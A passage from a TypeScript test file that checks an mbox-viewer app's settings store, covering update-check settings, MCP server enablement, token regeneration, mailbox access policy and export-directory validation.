    expect(getLang()).toBe("en");
    expect(s().toasts[s().toasts.length - 1]).toMatchObject({ kind: "error", message: "I/O: read-only" });
  });

  it("normalizeSettings keeps updates and defaults a missing one", async () => {
    const spy = vi.spyOn(mockApi, "getSettings");
    spy.mockResolvedValueOnce({ language: "en", mcp: { ...DEFAULT_MCP } } as unknown as Settings);
    await s().loadSettings();
    expect(s().settings.updates).toEqual(DEFAULT_UPDATES);
    spy.mockResolvedValueOnce({ ...withLang("en"), updates: { check: true, skipped: "0.12.0", last_checked: 7 } });
    await s().loadSettings();
    expect(s().settings.updates).toEqual({ check: true, skipped: "0.12.0", last_checked: 7 });
    spy.mockResolvedValueOnce({ ...withLang("en"), updates: { check: "yes", skipped: 3, last_checked: "soon" } } as unknown as Settings);
    await s().loadSettings();
    expect(s().settings.updates).toEqual(DEFAULT_UPDATES);
  });

  it("the mock stores updates.check and updates.skipped and keeps its own last_checked", async () => {
    window.localStorage.setItem(
      "mbox-viewer.settings",
      JSON.stringify({ language: "en", updates: { check: false, skipped: null, last_checked: 1700 } }),
    );
    const stored = await mockApi.setSettings({
      ...withLang("en"),
      updates: { check: true, skipped: "0.12.0", last_checked: 5 },
    });
    expect(stored.updates).toEqual({ check: true, skipped: "0.12.0", last_checked: 1700 });
    expect((await mockApi.getSettings()).updates).toEqual(stored.updates);
  });

  it("the open-settings event opens the settings panel", async () => {
    let fire: (() => void) | null = null;
    vi.spyOn(mockApi, "onOpenSettings").mockImplementation(async (cb) => {
      fire = cb;
      return () => {
        fire = null;
      };
    });
    const off = await connectBackendEvents();
    expect(s().settingsOpen).toBe(false);
    (fire as (() => void) | null)?.();
    expect(s().settingsOpen).toBe(true);
    off();
    expect(fire).toBeNull();
  });
});

describe("store: MCP server settings", () => {
  beforeEach(() => {
    setLang("en");
    resetMock();
    resetStore();
  });
  afterEach(() => vi.restoreAllMocks());

  it("starts from the safe defaults (disabled, no token, nothing shared)", () => {
    expect(s().settings).toEqual(withLang("system"));
  });

  it("enabling persists through the API and stores the token generated by the backend", async () => {
    const spy = vi.spyOn(mockApi, "setSettings");
    expect(await s().updateMcp({ enabled: true })).toBeNull();
    expect(spy).toHaveBeenCalledWith({ ...withLang("system"), mcp: { ...DEFAULT_MCP, enabled: true } });
    expect(s().settings.mcp.enabled).toBe(true);
    expect(s().settings.mcp.token).toMatch(HEX64);
    expect((await mockApi.getSettings()).mcp).toEqual(s().settings.mcp);
  });

  it("disabling keeps the token; re-enabling gives the same one back", async () => {
    await s().updateMcp({ enabled: true });
    const token = s().settings.mcp.token;
    await s().updateMcp({ enabled: false });
    expect(s().settings.mcp).toMatchObject({ enabled: false, token });
    await s().updateMcp({ enabled: true });
    expect(s().settings.mcp.token).toBe(token);
  });

  it("policy changes are applied at once and persisted", async () => {
    const pending = s().updateMcp({ allowed_mailboxes: ["a", "b"], allow_writes: true });
    expect(s().settings.mcp).toMatchObject({ allowed_mailboxes: ["a", "b"], allow_writes: true });
    await pending;
    expect((await mockApi.getSettings()).mcp).toMatchObject({ allowed_mailboxes: ["a", "b"], allow_writes: true });
  });

  it("a rejected export directory is returned (by code), and the previous settings are restored", async () => {
    await s().updateMcp({ export_dir: "/Users/emma/Exports" });
    const err = await s().updateMcp({ export_dir: "relative" });
    expect(err).toMatchObject({ code: "invalid_export_dir" });
    expect(s().settings.mcp.export_dir).toBe("/Users/emma/Exports");
    expect((await mockApi.getSettings()).mcp.export_dir).toBe("/Users/emma/Exports");
  });

  it("regenerateMcpToken stores the new token and keeps the policy", async () => {
    await s().updateMcp({ enabled: true, allowed_mailboxes: ["a"] });
    const before = s().settings.mcp.token;
    expect(await s().regenerateMcpToken()).toBe(true);
    expect(s().settings.mcp.token).toMatch(HEX64);
    expect(s().settings.mcp.token).not.toBe(before);
    expect(s().settings.mcp.allowed_mailboxes).toEqual(["a"]);
  });

  it("regenerateMcpToken failure is reported and changes nothing", async () => {
    await s().updateMcp({ enabled: true });
    const before = s().settings;
    vi.spyOn(mockApi, "regenerateMcpToken").mockRejectedValue({ kind: "io", message: "I/O: read-only", code: null, params: {} });
    expect(await s().regenerateMcpToken()).toBe(false);
    expect(s().settings).toEqual(before);
    expect(s().toasts[s().toasts.length - 1]).toMatchObject({ kind: "error", message: "I/O: read-only" });
  });

  it("a language change never reverts the token (the backend owns it)", async () => {
    await s().updateMcp({ enabled: true });
    await s().regenerateMcpToken();
    const token = s().settings.mcp.token;
    await s().setLanguage("fr");
    expect(s().settings.mcp.token).toBe(token);
    expect((await mockApi.getSettings()).mcp.token).toBe(token);
  });

  it("an answer that arrives after a newer change is ignored", async () => {
    let release: (v: Settings) => void = () => {};
    const slow = new Promise<Settings>((resolve) => (release = resolve));
    const real = mockApi.setSettings.bind(mockApi);
    vi.spyOn(mockApi, "setSettings").mockImplementationOnce(() => slow).mockImplementation(real);
    const first = s().updateMcp({ allow_writes: true });
    await s().updateMcp({ allowed_mailboxes: ["x"] });
    release({ ...withLang("system"), mcp: { ...DEFAULT_MCP, allow_writes: true } });
    await first;
    expect(s().settings.mcp).toMatchObject({ allow_writes: true, allowed_mailboxes: ["x"] });
  });

  it("settings from the backend are normalized (malformed token = disabled)", async () => {
    vi.spyOn(mockApi, "getSettings").mockResolvedValue({
      language: "en",
      mcp: { enabled: true, token: "nothex", allowed_mailboxes: ["a"], allow_writes: true, export_dir: null },
      updates: { ...DEFAULT_UPDATES },
    });
    await s().loadSettings();
    expect(s().settings.mcp).toEqual({ ...DEFAULT_MCP, allowed_mailboxes: ["a"], allow_writes: true });
    vi.spyOn(mockApi, "getSettings").mockResolvedValue({ language: "en" } as unknown as Settings);
    await s().loadSettings();
    expect(s().settings).toEqual(withLang("en"));
  });
});
